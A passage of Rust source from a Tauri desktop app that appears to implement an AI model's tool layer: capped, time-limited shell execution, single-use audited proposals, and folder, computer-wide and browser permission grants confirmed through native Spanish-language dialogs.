    trash::move_to_trash(trash::trash_home().as_deref(), path)?;
    Ok(ToolOutcome {
        action: "delete_path".into(),
        summary: format!("moved {} to the trash", path.display()),
        ..Default::default()
    })
}

/// Captured process output for `run_command`.
#[derive(Debug, Clone)]
pub struct CmdOutput {
    pub stdout: String,
    pub stderr: String,
    pub exit_code: Option<i32>,
    pub timed_out: bool,
    pub stdout_truncated: bool,
    pub stderr_truncated: bool,
}

/// Spawn `cmd` in `cwd` through the platform shell, capture output with the
/// 64 KiB cap and kill the process after `timeout`. Experimental (S7).
///
/// Unix: the child runs in its OWN process group (`process_group(0)`), so
/// the timeout kill takes the whole tree via `killpg` — without it, a forked
/// grandchild that outlives the shell keeps the pipes open and the drain
/// threads blocked. Residual: grandchildren that survive the kill (killed
/// group members only; a double-fork daemon reparents to init) keep the
/// abandoned reader threads alive until their pipe writers close — `execute`
/// still returns after `DRAIN_GRACE` with the output collected so far.
pub fn run_captured(cmd: &str, cwd: &Path, timeout: Duration) -> Result<CmdOutput, Rejection> {
    #[cfg(unix)]
    let (program, args): (&str, Vec<String>) = ("sh", vec!["-c".into(), cmd.to_string()]);
    #[cfg(windows)]
    let (program, args): (&str, Vec<String>) = ("cmd", vec!["/C".into(), cmd.to_string()]);
    // Hidden on Windows: no console window flashes per command.
    let mut command = crate::process::hidden_command(program);
    command
        .args(&args)
        .current_dir(cwd)
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped());
    #[cfg(unix)]
    {
        use std::os::unix::process::CommandExt;
        // Own process group (pgid = pid): the timeout kill can then take the
        // whole tree with one killpg instead of just the shell.
        command.process_group(0);
    }
    let mut child = command
        .spawn()
        .map_err(|err| io_rejection("cannot spawn command", err))?;
    // Stop for this conversation can end it (see `process::ConversationScope`).
    let _running = crate::process::register_running(child.id());

    // Reader threads drain the pipes (streaming chunks through a channel,
    // discarding beyond the cap) so the child never blocks on a full pipe;
    // killing on timeout then works. The receiver waits BOUNDED (B3): a
    // pipe-holding grandchild must not block `execute` forever.
    use std::io::Read;
    use std::sync::mpsc::{self, Receiver, RecvTimeoutError};

    /// Streamed drain: sends (chunk, false) as data arrives and a final
    /// (empty, truncated) sentinel at EOF. An abandoned receiver (grace
    /// expired) makes sends fail, which stops the thread early.
    fn drain_capped<R: Read + Send + 'static>(mut stream: R) -> Receiver<(Vec<u8>, bool)> {
        let (tx, rx) = mpsc::channel();
        std::thread::spawn(move || {
            let mut buffered = 0usize;
            let mut chunk = [0u8; 8192];
            let mut truncated = false;
            loop {
                match stream.read(&mut chunk) {
                    Ok(0) => break,
                    Ok(read_len) => {
                        let room = MAX_OUTPUT_BYTES.saturating_sub(buffered);
                        if room == 0 {
                            truncated = true; // keep draining, discard the rest
                        } else {
                            let take = read_len.min(room);
                            if tx.send((chunk[..take].to_vec(), false)).is_err() {
                                break; // receiver gone — abandon the drain
                            }
                            buffered += take;
                            if take < read_len {
                                truncated = true;
                            }
                        }
                    }
                    Err(_) => break,
                }
            }
            let _ = tx.send((Vec::new(), truncated)); // EOF sentinel
        });
        rx
    }

    /// Bounded receive: accumulates streamed chunks until the EOF sentinel,
    /// the DRAIN_GRACE deadline, or the sender disappearing. The deadline
    /// and disconnect paths return the partial output marked truncated.
    fn recv_drained(rx: Receiver<(Vec<u8>, bool)>) -> (Vec<u8>, bool) {
        let mut buffer = Vec::new();
        let deadline = Instant::now() + DRAIN_GRACE;
        loop {
            let remaining = deadline.saturating_duration_since(Instant::now());
            match rx.recv_timeout(remaining) {
                Ok((chunk, false)) => buffer.extend_from_slice(&chunk),
                Ok((_, truncated)) => return (buffer, truncated), // EOF sentinel
                Err(RecvTimeoutError::Timeout | RecvTimeoutError::Disconnected) => {
                    // Incomplete: pipe still open after the grace (or the
                    // reader died) — return what we have, marked truncated.
                    return (buffer, true);
                }
            }
        }
    }

    let stdout_rx = drain_capped(
        child
            .stdout
            .take()
            .ok_or_else(|| Rejection::new("io", "command stdout unavailable"))?,
    );
    let stderr_rx = drain_capped(
        child
            .stderr
            .take()
            .ok_or_else(|| Rejection::new("io", "command stderr unavailable"))?,
    );

    let deadline = Instant::now() + timeout;
    let mut timed_out = false;
    let status: Option<std::process::ExitStatus> = loop {
        match child.try_wait() {
            Ok(Some(status)) => break Some(status),
            Ok(None) => {
                if Instant::now() >= deadline {
                    kill_command(&mut child);
                    timed_out = true;
                    break None;
                }
                std::thread::sleep(Duration::from_millis(25));
            }
            Err(err) => return Err(io_rejection("cannot wait for command", err)),
        }
    };
    let (stdout_bytes, stdout_truncated) = recv_drained(stdout_rx);
    let (stderr_bytes, stderr_truncated) = recv_drained(stderr_rx);
    Ok(CmdOutput {
        stdout: String::from_utf8_lossy(&stdout_bytes).into_owned(),
        stderr: String::from_utf8_lossy(&stderr_bytes).into_owned(),
        exit_code: status.and_then(|status| status.code()),
        timed_out,
        stdout_truncated,
        stderr_truncated,
    })
}

/// Kill the command's whole process tree and reap it
/// ([`crate::process::kill_tree`]). Unix: SIGKILL the process GROUP the
/// child leads (`process_group(0)`), so forked children die with it and
/// release the pipes; a plain `child.kill()` would leave them holding the
/// pipes and block the drain threads. Windows: `child.kill()` alone only
/// ends `cmd.exe` and its programs would keep running invisibly (no
/// console window), so the tree is ended first.
fn kill_command(child: &mut std::process::Child) {
    crate::process::kill_tree(child.id());
    let _ = child.kill();
    let _ = child.wait();
}

/// Claim a proposal (single-use) and execute the exact stored action.
/// Audit: `approve` when claimed, `execute` with the outcome.
pub fn execute(
    dir: &Path,
    state: &ToolsState,
    proposal_id: &str,
) -> Result<ToolOutcome, Rejection> {
    let claimed = {
        let mut map = state
            .inner
            .lock()
            .map_err(|_| Rejection::new("io", "tools state poisoned"))?;
        // Expiry check BEFORE claiming: an expired proposal is removed and
        // can never be executed (single-use, TTL 5 minutes).
        if map
            .get(proposal_id)
            .is_some_and(|proposal| proposal.created_at.elapsed() > state.ttl)
        {
            map.remove(proposal_id);
            return Err(Rejection::new(
                "expired",
                "proposal expired (TTL 5 minutes), ask for a new one",
            ));
        }
        map.remove(proposal_id)
            .ok_or_else(|| Rejection::new("unknown_proposal", "no pending proposal with this id"))?
    };
    audit_event(
        dir,
        AuditEntry {
            ts: audit::timestamp_now_rfc3339(),
            event: "approve".into(),
            action: claimed.action.kind().into(),
            outcome: "ok".into(),
            grant_id: claimed.grant_id.clone(),
            profile_id: Some(claimed.profile_id.clone()),
            detail: Some(match claimed.conversation_id {
                Some(conversation_id) => {
                    format!("conversation {conversation_id}: proposal claimed for execute")
                }
                None => "proposal claimed for execute".to_string(),
            }),
        },
    )?;
    // Commands this action spawns belong to its conversation: Stop ends them.
    let _scope = crate::process::ConversationScope::enter(claimed.conversation_id);
    match execute_proposal_with(dir, &claimed, &session_grants(state, &claimed)) {
        Ok(outcome) => {
            audit_event(
                dir,
                AuditEntry {
                    ts: audit::timestamp_now_rfc3339(),
                    event: "execute".into(),
                    action: claimed.action.kind().into(),
                    outcome: "ok".into(),
                    grant_id: claimed.grant_id.clone(),
                    profile_id: Some(claimed.profile_id.clone()),
                    detail: Some(outcome.summary.clone()),
                },
            )?;
            Ok(outcome)
        }
        Err(rejection) => {
            audit_event(
                dir,
                AuditEntry {
                    ts: audit::timestamp_now_rfc3339(),
                    event: "execute".into(),
                    action: claimed.action.kind().into(),
                    outcome: "error".into(),
                    grant_id: claimed.grant_id.clone(),
                    profile_id: Some(claimed.profile_id.clone()),
                    detail: Some(format!("kind={}: {}", rejection.kind, rejection.message)),
                },
            )?;
            Err(rejection)
        }
    }
}

/// Discard a proposal. Unknown/expired ids are a no-op (outcome `ignored`).
pub fn deny(dir: &Path, state: &ToolsState, proposal_id: &str) -> Result<(), String> {
    let removed = {
        let mut map = state
            .inner
            .lock()
            .map_err(|_| "tools state poisoned".to_string())?;
        map.remove(proposal_id)
    };
    audit::append(
        dir,
        &AuditEntry {
            ts: audit::timestamp_now_rfc3339(),
            event: "deny".into(),
            action: removed
                .as_ref()
                .map(|proposal| proposal.action.kind().to_string())
                .unwrap_or_else(|| "unknown".into()),
            outcome: if removed.is_some() { "ok" } else { "ignored" }.into(),
            grant_id: removed
                .as_ref()
                .and_then(|proposal| proposal.grant_id.clone()),
            profile_id: removed.as_ref().map(|proposal| proposal.profile_id.clone()),
            detail: removed.as_ref().map(|proposal| proposal.summary.clone()),
        },
    )?;
    Ok(())
}

// ------------------------------------------------------------ commands --
//
// P0-3 regression note: every command below that opens a NATIVE dialog
// (folder picker, confirmation) is `async` and runs the plugin's blocking
// call on Tauri's blocking pool (`spawn_blocking`). Tauri v2 runs SYNC
// commands on the main thread, and the dialog plugin's `blocking_*` calls
// wait for the main thread to show the dialog — a sync command calling
// them deadlocks the app (the "Choose folder…" hang on macOS). Never call
// `blocking_pick_folder` / `blocking_show` from a sync command again.

/// Run a blocking native-dialog closure off both the main thread and the
/// async runtime's worker threads. A panicked/cancelled join is treated as
/// "no answer" (`None`), which every caller maps to "nothing granted".
async fn off_main_thread<T, F>(work: F) -> Option<T>
where
    T: Send + 'static,
    F: FnOnce() -> T + Send + 'static,
{
    tauri::async_runtime::spawn_blocking(work).await.ok()
}

/// Two-button native confirmation (renderer-proof: a compromised renderer
/// cannot fake, suppress or auto-confirm it). Must run off the main thread.
fn native_confirm(app: &AppHandle, title: &str, text: String, ok: &str, cancel: &str) -> bool {
    use tauri_plugin_dialog::{DialogExt, MessageDialogButtons, MessageDialogKind};
    app.dialog()
        .message(text)
        .title(title)
        .kind(MessageDialogKind::Warning)
        .buttons(MessageDialogButtons::OkCancelCustom(
            ok.to_string(),
            cancel.to_string(),
        ))
        .blocking_show()
}

/// Register a folder grant for a profile. The ONLY way in is the NATIVE
/// folder picker opened from the Rust core (external review B1): the picked
/// path never crosses the renderer, so a compromised renderer cannot add a
/// grant by typing a path. Returns None when the user cancels the picker.
///
/// `mode` (S13, optional; `ask` when absent, although the UI sends `allow`
/// for new folders since 0.2.16) picks the approval mode at grant time;
/// `allow` additionally requires the native confirmation of
/// [`confirm_allow_mode`] and falls back to `ask` when declined. A folder
/// that was already granted keeps its stored mode.
///
/// `async` on purpose (P0-3): see the regression note above.
#[tauri::command]
pub async fn tools_grant_add(
    app: AppHandle,
    profile_id: String,
    mode: Option<String>,
) -> Result<Option<grants::Grant>, Rejection> {
    use tauri_plugin_dialog::DialogExt;
    let dir = data_dir(&app).map_err(|err| Rejection::new("io", err))?;
    if !profile::is_known_profile_id(&profile_id) {
        return Err(Rejection::new("protocol", "unknown profile"));
    }
    let requested_mode = match mode.as_deref() {
        Some(raw) => ApprovalMode::parse(raw)?,
        None => ApprovalMode::Ask,
    };
    let picker_app = app.clone();
    let picked = off_main_thread(move || picker_app.dialog().file().blocking_pick_folder())
        .await
        .flatten();
    let Some(picked) = picked else {
        // User cancelled the picker — not an error, nothing granted.
        return Ok(None);
    };
    let path = picked.into_path().map_err(|err| {
        Rejection::new(
            "protocol",
            format!("picker returned an unusable path: {err}"),
        )
    })?;
    let canonical = std::fs::canonicalize(&path).map_err(|err| {
        Rejection::new(
            "protocol",
            format!("cannot resolve folder {}: {err}", path.display()),
        )
    })?;
    if !canonical.is_dir() {
        return Err(Rejection::new("protocol", "grant path must be a folder"));
    }
    // B2: protected-scope policy — the app data dir (tool config, audit
    // log, profiles, chat DB), the filesystem root, $HOME itself, and any
    // folder that CONTAINS the app data dir are all rejected. The whole
    // computer is only reachable through the explicit computer-wide mode.
    grants::validate_grant_scope(
        &canonical,
        crate::realm::root_of(&dir),
        std::env::home_dir().as_deref(),
    )?;
    let mut store = load_store(&dir)?;
    // Re-picking a folder that is already granted returns it unchanged: its
    // stored mode is the user's choice and is never switched from here.
    let already_granted = store
        .grants
        .iter()
        .any(|grant| grant.profile_id == profile_id && grant.canonical_path == canonical);
    let grant_id = uuid::Uuid::new_v4().to_string();
    let grant = store
        .add_grant(
            grant_id,
            &profile_id,
            canonical.clone(),
            audit::timestamp_now_rfc3339(),
        )
        .map_err(|err| Rejection::new("io", err))?;
    grants::save(&dir, &store).map_err(|err| Rejection::new("io", err))?;
    audit_event(
        &dir,
        AuditEntry {
            ts: audit::timestamp_now_rfc3339(),
            event: "grant_add".into(),
            action: "grant".into(),
            outcome: "ok".into(),
            grant_id: Some(grant.id.clone()),
            profile_id: Some(profile_id.clone()),
            detail: Some(format!("granted folder {}", canonical.display())),
        },
    )?;
    if requested_mode == ApprovalMode::Allow && !already_granted {
        return apply_mode(&app, &dir, &grant.id, ApprovalMode::Allow)
            .await
            .map(Some);
    }
    Ok(Some(grant))
}

/// Native text confirming that the WHOLE computer stops asking (R22).
const COMPUTER_WIDE_ALLOW_TEXT: &str = "El asistente podrá leer, crear, cambiar, \
mover y borrar CUALQUIER archivo de tu usuario SIN preguntarte cada vez: \
documentos, fotos, descargas…\n\nLas acciones cubiertas se hacen sin preguntar, \
también los borrados. También podrá ejecutar órdenes sin preguntar, si tienes \
activadas las órdenes.\n\nLas carpetas que tengas en \"Preguntar siempre\" \
seguirán preguntando. Los datos de esta aplicación, las carpetas protegidas y \
los archivos sensibles siguen bloqueados. Puedes volver a \"Preguntar siempre\" \
cuando quieras.";

/// Native confirmation before a grant stops asking (S13; computer-wide
/// since R22). The renderer cannot fake it, so a compromised renderer
/// cannot silently switch a grant to `allow`.
async fn confirm_allow_mode(app: &AppHandle, grant: &grants::Grant) -> bool {
    let dialog_app = app.clone();
    let text = match grant.scope {
        GrantScope::ComputerWide => COMPUTER_WIDE_ALLOW_TEXT.to_string(),
        GrantScope::Folder => format!(
            "El asistente podrá leer, crear, cambiar, mover y borrar archivos en esta \
             carpeta SIN preguntarte cada vez:\n\n{}\n\nTambién podrá ejecutar órdenes \
             dentro de ella sin preguntar, si tienes activadas las órdenes.\n\n\
             Las carpetas protegidas y los archivos sensibles siguen bloqueados. \
             Puedes volver a \"Preguntar siempre\" cuando quieras.",
            grant.canonical_path.display()
        ),
    };
    off_main_thread(move || {
        native_confirm(
            &dialog_app,
            "Permitir sin preguntar",
            text,
            "Permitir sin preguntar",
            "Cancelar",
        )
    })
    .await
    .unwrap_or(false)
}

/// Switch a grant's mode: `allow` only after the native confirmation
/// (declined → the grant stays as it is). Audited as a settings event.
async fn apply_mode(
    app: &AppHandle,
    dir: &Path,
    grant_id: &str,
    mode: ApprovalMode,
) -> Result<grants::Grant, Rejection> {
    let current = load_store(dir)?
        .grant_by_id(grant_id)
        .cloned()
        .ok_or_else(|| Rejection::new("not_found", "no grant with this id"))?;
    if mode == ApprovalMode::Allow
        && current.mode != ApprovalMode::Allow
        && !confirm_allow_mode(app, &current).await
    {
        audit_event(
            dir,
            AuditEntry {
                ts: audit::timestamp_now_rfc3339(),
                event: "settings".into(),
                action: "grant_mode".into(),
                outcome: "ignored".into(),
                grant_id: Some(grant_id.to_string()),
                profile_id: Some(current.profile_id.clone()),
                detail: Some("allow mode declined in the native dialog".into()),
            },
        )?;
        return Ok(current);
    }
    // Reload after the (possibly long) dialog: never write back a stale store.
    let mut store = load_store(dir)?;
    let updated = store.set_mode(grant_id, mode)?;
    grants::save(dir, &store).map_err(|err| Rejection::new("io", err))?;
    audit_event(
        dir,
        AuditEntry {
            ts: audit::timestamp_now_rfc3339(),
            event: "settings".into(),
            action: "grant_mode".into(),
            outcome: "ok".into(),
            grant_id: Some(grant_id.to_string()),
            profile_id: Some(updated.profile_id.clone()),
            detail: Some(format!(
                "mode {} for {}",
                match mode {
                    ApprovalMode::Ask => "ask",
                    ApprovalMode::Allow => "allow",
                },
                updated.canonical_path.display()
            )),
        },
    )?;
    Ok(updated)
}

/// The stored approval mode of a grant (folder or computer-wide).
#[tauri::command]
pub fn tools_grant_mode_get(app: AppHandle, grant_id: String) -> Result<ApprovalMode, Rejection> {
    let dir = data_dir(&app).map_err(|err| Rejection::new("io", err))?;
    load_store(&dir)?
        .grant_by_id(&grant_id)
        .map(|grant| grant.mode)
        .ok_or_else(|| Rejection::new("not_found", "no grant with this id"))
}

/// Switch a grant between `ask` and `allow` (Settings, S13; the
/// computer-wide grant too since R22). `allow` requires the native
/// confirmation.
/// Returns the grant as stored afterwards (unchanged when declined).
///
/// `async` on purpose (P0-3): it may show a native dialog.
#[tauri::command]
pub async fn tools_grant_set_mode(
    app: AppHandle,
    grant_id: String,
    mode: String,
) -> Result<grants::Grant, Rejection> {
    let mode = ApprovalMode::parse(&mode)?;
    let dir = data_dir(&app).map_err(|err| Rejection::new("io", err))?;
    apply_mode(&app, &dir, &grant_id, mode).await
}

/// Native warning shown before the computer-wide mode is enabled in `ask`
/// mode. Plain language: the target user is not technical.
const COMPUTER_WIDE_WARNING: &str = "Vas a dar acceso a TODO tu equipo.\n\n\
El asistente podrá pedirte permiso para leer, crear o cambiar cualquier \
archivo de tu usuario: documentos, fotos, descargas…\n\n\
Seguirá pidiéndote confirmación antes de CADA acción, pero si aceptas algo \
por error puede borrar o estropear archivos importantes.\n\n\
Úsalo solo si sabes lo que estás haciendo. Puedes volver a una carpeta \
privada en cualquier momento.";

/// The native warning for enabling the computer-wide mode with `mode`
/// (R22): `allow` gets its own, louder text, so ONE native confirmation
/// covers both the scope and the mode the user picked.
fn computer_wide_warning(mode: ApprovalMode) -> String {
    match mode {
        ApprovalMode::Ask => COMPUTER_WIDE_WARNING.to_string(),
        ApprovalMode::Allow => format!(
            "Vas a dar acceso a TODO tu equipo SIN que te pregunte.\n\n\
             {COMPUTER_WIDE_ALLOW_TEXT}\n\nÚsalo solo si sabes lo que estás haciendo."
        ),
    }
}

/// Enable the computer-wide workspace mode for a profile (P1-5): a grant
/// rooted at `$HOME` with scope `computer_wide`. The core accepts it ONLY
/// after the user confirms a NATIVE warning dialog (the renderer cannot
/// fake that confirmation). `mode` (R22, `"ask"` by default) is the
/// approval mode the user picked; the native warning names it, so `allow`
/// is confirmed natively like a folder's. The app data dir and the
/// deny-lists stay off limits under both modes, and folders in `ask` keep
/// asking ([`grants::GrantsStore::governing_mode`]). Returns None when the
/// user declines.
#[tauri::command]
pub async fn tools_grant_computer_wide(
    app: AppHandle,
    profile_id: String,
    mode: Option<String>,
) -> Result<Option<grants::Grant>, Rejection> {
    let mode = match mode.as_deref() {
        Some(raw) => ApprovalMode::parse(raw)?,
        None => ApprovalMode::Ask,
    };
    let dir = data_dir(&app).map_err(|err| Rejection::new("io", err))?;
    if !profile::is_known_profile_id(&profile_id) {
        return Err(Rejection::new("protocol", "unknown profile"));
    }
    let home = std::env::home_dir()
        .ok_or_else(|| Rejection::new("protocol", "cannot locate your user folder"))?;
    let canonical_home = std::fs::canonicalize(&home)
        .map_err(|err| Rejection::new("io", format!("cannot resolve user folder: {err}")))?;
    grants::validate_computer_wide_root(&canonical_home, crate::realm::root_of(&dir))?;

    let dialog_app = app.clone();
    let confirmed = off_main_thread(move || {
        native_confirm(
            &dialog_app,
            "Acceso a todo el equipo",
            computer_wide_warning(mode),
            "Activar bajo mi responsabilidad",
            "Cancelar",
        )
    })
    .await
    .unwrap_or(false);
    if !confirmed {
        audit_event(
            &dir,
            AuditEntry {
                ts: audit::timestamp_now_rfc3339(),
                event: "grant_add".into(),
                action: "grant".into(),
                outcome: "ignored".into(),
                grant_id: None,
                profile_id: Some(profile_id),
                detail: Some("computer-wide mode declined in the native dialog".into()),
            },
        )?;
        return Ok(None);
    }

    let mut store = load_store(&dir)?;
    let grant = store.add_computer_wide_grant(
        uuid::Uuid::new_v4().to_string(),
        &profile_id,
        canonical_home.clone(),
        audit::timestamp_now_rfc3339(),
        mode,
    );
    grants::save(&dir, &store).map_err(|err| Rejection::new("io", err))?;
    audit_event(
        &dir,
        AuditEntry {
            ts: audit::timestamp_now_rfc3339(),
            event: "grant_add".into(),
            action: "grant".into(),
            outcome: "ok".into(),
            grant_id: Some(grant.id.clone()),
            profile_id: Some(profile_id),
            detail: Some(format!(
                "computer-wide mode enabled at {} (mode {})",
                canonical_home.display(),
                match mode {
                    ApprovalMode::Ask => "ask",
                    ApprovalMode::Allow => "allow",
                }
            )),
        },
    )?;
    Ok(Some(grant))
}

#[tauri::command]
pub fn tools_grant_list(app: AppHandle) -> Result<Vec<grants::Grant>, String> {
    let dir = data_dir(&app)?;
    let store = grants::load_or_seed(&dir)?;
    Ok(store.grants)
}

#[tauri::command]
pub fn tools_grant_revoke(app: AppHandle, grant_id: String) -> Result<bool, String> {
    let dir = data_dir(&app)?;
    let mut store = grants::load_or_seed(&dir)?;
    let removed = store.revoke(&grant_id);
    if removed {
        grants::save(&dir, &store)?;
        audit::append(
            &dir,
            &AuditEntry {
                ts: audit::timestamp_now_rfc3339(),
                event: "grant_revoke".into(),
                action: "grant".into(),
                outcome: "ok".into(),
                grant_id: Some(grant_id),
                profile_id: None,
                detail: None,
            },
        )?;
    }
    Ok(removed)
}

#[tauri::command]
pub fn tools_settings_get(app: AppHandle) -> Result<ToolsSettingsView, String> {
    let dir = data_dir(&app)?;
    let store = grants::load_or_seed(&dir)?;
    let state = app.state::<ToolsState>();
    Ok(ToolsSettingsView {
        tools_allow_run_command: store.tools_allow_run_command,
        browser_mode: store.browser_mode,
        browser_session_allow: state.browser_session_allowed(),
        browser_backend: store.browser_backend,
    })
}

/// Effective in-app browser permission: the stored mode or the in-memory
/// session allow. Pure.
pub fn browser_allows(mode: ApprovalMode, session_allow: bool) -> bool {
    mode == ApprovalMode::Allow || session_allow
}

/// The stored grants of the running app, if they can be read.
fn stored_grants(app: &AppHandle) -> Result<grants::GrantsStore, String> {
    data_dir(app).and_then(|dir| grants::load_or_seed(&dir))
}

/// [`browser_allows`] for the running app. Any failure to read the store
/// reads as "ask" (fail closed).
pub(crate) fn browser_allows_without_asking(app: &AppHandle) -> bool {
    let state = app.state::<ToolsState>();
    let stored = stored_grants(app).map_or(ApprovalMode::Ask, |store| store.browser_mode);
    browser_allows(stored, state.browser_session_allowed())
}

/// The browser the assistant drives for the running app. Any failure to
/// read the store reads as the in-app browser.
pub(crate) fn browser_backend(app: &AppHandle) -> grants::BrowserBackendKind {
    stored_grants(app)
        .map(|store| store.browser_backend)
        .unwrap_or_default()
}

/// The warning both browser dialogs open with.
const BROWSER_RISK_TEXT: &str =
    "Las páginas web pueden contener texto pensado para engañar al asistente.";

/// The native confirmation for letting the browser work without asking
/// (`session`: only until the app quits). Spanish like every core dialog.
fn browser_allow_dialog(session: bool) -> (&'static str, String, &'static str) {
    let until = if session {
        " hasta que cierres la aplicación"
    } else {
        ""
    };
    (
        if session {
            "Navegador sin preguntar en esta sesión"
        } else {
            "Navegador sin preguntar"
        },
        format!(
            "El asistente usará páginas web sin pedirte permiso para cada sitio, también para \
             enviar, publicar o borrar en ellas, y, después de navegar, hará órdenes y \
             cambios sin preguntar en las carpetas con \"Permitir sin preguntar\"{until}.\n\n\
             {BROWSER_RISK_TEXT} Entrar en cuentas, pagar y abrir direcciones de tu red \
             local seguirán preguntando."
        ),
        if session {
            "Permitir en esta sesión"
        } else {
            "Permitir sin preguntar"
        },
    )
}

/// Show a native (title, text, accept) confirmation off the main thread;
/// anything but a yes is a no.
async fn confirm_dialog(app: &AppHandle, dialog: (&'static str, String, &'static str)) -> bool {
    let dialog_app = app.clone();
    off_main_thread(move || {
        let (title, text, accept) = dialog;
        native_confirm(&dialog_app, title, text, accept, "Cancelar")
    })
    .await
    .unwrap_or(false)
}

async fn confirm_browser_allow(app: &AppHandle, session: bool) -> bool {
    confirm_dialog(app, browser_allow_dialog(session)).await
}

/// Store the browser permission mode and audit it. Choosing `ask` also
/// ends a session allow ("Preguntar siempre" means it). The confirmation
/// for `allow` happens before (in the command).
pub(crate) fn apply_browser_mode(
    dir: &Path,
    state: &ToolsState,
    mode: ApprovalMode,
) -> Result<(), String> {
    let mut store = grants::load_or_seed(dir)?;
    store.browser_mode = mode;
    store.browser_mode_promoted = true;
    grants::save(dir, &store)?;
    if mode == ApprovalMode::Ask {
        state.set_browser_session_allow(false);
    }
    audit::append(
        dir,
        &AuditEntry {
            ts: audit::timestamp_now_rfc3339(),
            event: "settings".into(),
            action: "browser_mode".into(),
            outcome: "ok".into(),
            grant_id: None,
            profile_id: None,
            detail: Some(
                match mode {
                    ApprovalMode::Ask => "ask",
                    ApprovalMode::Allow => "allow",
                }
                .to_string(),
            ),
        },
    )
}

/// `"in_app"` or `"extension"`; anything else is refused (never read as
/// a default). Pure.
pub(crate) fn parse_browser_backend(raw: &str) -> Result<grants::BrowserBackendKind, String> {
    match raw {
        "in_app" => Ok(grants::BrowserBackendKind::InApp),
        "extension" => Ok(grants::BrowserBackendKind::Extension),
        _ => Err(format!("unknown browser backend {raw:?}")),
    }
}

/// The native confirmation for letting the assistant drive the user's own
/// Chrome (with their open sessions). Spanish like every core dialog.
fn browser_backend_dialog() -> (&'static str, String, &'static str) {
    (
        "Usar tu Chrome",
        format!(
            "El asistente navegará en tu Chrome, con las sesiones que tengas abiertas, \
             en un grupo de pestañas propio que puedes parar en cualquier momento.\n\n\
             {BROWSER_RISK_TEXT} Si eliges \"Preguntar siempre\", te preguntará antes de \
             usar cada web nueva y antes de enviar, publicar o borrar; entrar en cuentas, \
             pagar y abrir direcciones de tu red local preguntan siempre."
        ),
        "Usar mi Chrome",
    )
}

async fn confirm_browser_backend(app: &AppHandle) -> bool {
    confirm_dialog(app, browser_backend_dialog()).await
}

/// Store which browser the assistant drives and audit it. The
/// confirmation for `extension` happens before (in the command). A reply
/// that is already running keeps the browser it was offered.
pub(crate) fn apply_browser_backend(
    dir: &Path,
    backend: grants::BrowserBackendKind,
) -> Result<(), String> {
    let mut store = grants::load_or_seed(dir)?;
    store.browser_backend = backend;
    grants::save(dir, &store)?;
    audit::append(
        dir,
        &AuditEntry {
            ts: audit::timestamp_now_rfc3339(),
            event: "settings".into(),
            action: "browser_backend".into(),
            outcome: "ok".into(),
            grant_id: None,
            profile_id: None,
            detail: Some(backend.as_str().to_string()),
        },
    )
}

/// Turn on the session allow and audit it (after the confirmation).
pub(crate) fn apply_browser_session_allow(dir: &Path, state: &ToolsState) -> Result<(), String> {
    state.set_browser_session_allow(true);
    audit::append(
        dir,
        &AuditEntry {
            ts: audit::timestamp_now_rfc3339(),
            event: "settings".into(),
            action: "browser_mode".into(),
            outcome: "ok".into(),
            grant_id: None,
            profile_id: None,
            detail: Some("allow for this session".into()),
        },
    )
}

/// Set the in-app browser permission mode (`"ask"` / `"allow"`). `allow`
/// lowers a safety default, so it is confirmed by a NATIVE dialog the
/// renderer cannot fake (not asked again when already stored); `ask`
/// needs nothing. Returns the stored mode.
#[tauri::command]
pub async fn tools_set_browser_mode(app: AppHandle, mode: String) -> Result<ApprovalMode, String> {
    let mode = ApprovalMode::parse(&mode).map_err(|rejection| rejection.message)?;
    let dir = data_dir(&app)?;
    let stored = grants::load_or_seed(&dir)?.browser_mode;
    if mode == ApprovalMode::Allow
        && stored != ApprovalMode::Allow
        && !confirm_browser_allow(&app, false).await
    {
        return Err("declined".into());
    }
    apply_browser_mode(&dir, &app.state::<ToolsState>(), mode)?;
    Ok(mode)
}

/// Choose which browser the assistant drives (`"in_app"` /
/// `"extension"`). Moving to the user's own Chrome is confirmed by a
/// NATIVE dialog the renderer cannot fake (not asked again when already
/// stored); back to the in-app browser needs nothing. Returns the stored
/// backend.
#[tauri::command]
pub async fn tools_set_browser_backend(
    app: AppHandle,
    backend: String,
) -> Result<grants::BrowserBackendKind, String> {
    let backend = parse_browser_backend(&backend)?;
    let dir = data_dir(&app)?;
    let stored = grants::load_or_seed(&dir)?.browser_backend;
    if backend == grants::BrowserBackendKind::Extension
        && stored != backend
        && !confirm_browser_backend(&app).await
    {
        return Err("declined".into());
    }
    apply_browser_backend(&dir, backend)?;
    Ok(backend)
}

/// Let the in-app browser work without asking until the app quits (the
/// chat suggestion's "only this session"). Native-confirmed like
/// [`tools_set_browser_mode`]; nothing is asked when it already allows.
#[tauri::command]
pub async fn tools_browser_allow_for_session(app: AppHandle) -> Result<(), String> {
    if browser_allows_without_asking(&app) {
        return Ok(());
    }
    if !confirm_browser_allow(&app, true).await {
        return Err("declined".into());
    }
    let dir = data_dir(&app)?;
    apply_browser_session_allow(&dir, &app.state::<ToolsState>())
}

/// `async` on purpose (P0-3): enabling shows a native dialog — see the
/// regression note at the top of this section.
#[tauri::command]
pub async fn tools_set_run_command_enabled(app: AppHandle, enabled: bool) -> Result<(), String> {
    if enabled {
        // B1: re-enabling the shell tool must be confirmed by a NATIVE
        // dialog the renderer cannot fake (S15: ON by default, but a switch
        // the user turned off is only turned back on by the user).
        let dialog_app = app.clone();
        let confirmed = off_main_thread(move || {
            native_confirm(
                &dialog_app,
                "Ejecutar órdenes",
                "El asistente podrá EJECUTAR ÓRDENES en tu equipo, dentro de tus carpetas \
                 de trabajo.\n\nUna orden puede hacer cualquier cosa que harías tú: leer \
                 archivos, usar internet o cambiar ajustes. Te pedirá confirmación antes de \
                 cada una, salvo en carpetas que tengas en \"Permitir sin preguntar\"."
                    .to_string(),
                "Activar",
                "Cancelar",
            )
        })
        .await
        .unwrap_or(false);
        if !confirmed {
            let dir = data_dir(&app)?;
            audit::append(
                &dir,
                &AuditEntry {
                    ts: audit::timestamp_now_rfc3339(),
                    event: "settings".into(),
                    action: "run_command".into(),
                    outcome: "ignored".into(),
                    grant_id: None,
                    profile_id: None,
                    detail: Some("user declined the native confirmation dialog".into()),
                },
            )?;
            return Err("declined".into());
        }
    }
    let dir = data_dir(&app)?;
    let mut store = grants::load_or_seed(&dir)?;
    store.set_run_command_enabled(enabled);
    grants::save(&dir, &store)?;
    audit::append(
        &dir,
        &AuditEntry {
            ts: audit::timestamp_now_rfc3339(),
            event: "settings".into(),
            action: "run_command".into(),
            outcome: "ok".into(),
            grant_id: None,
            profile_id: None,
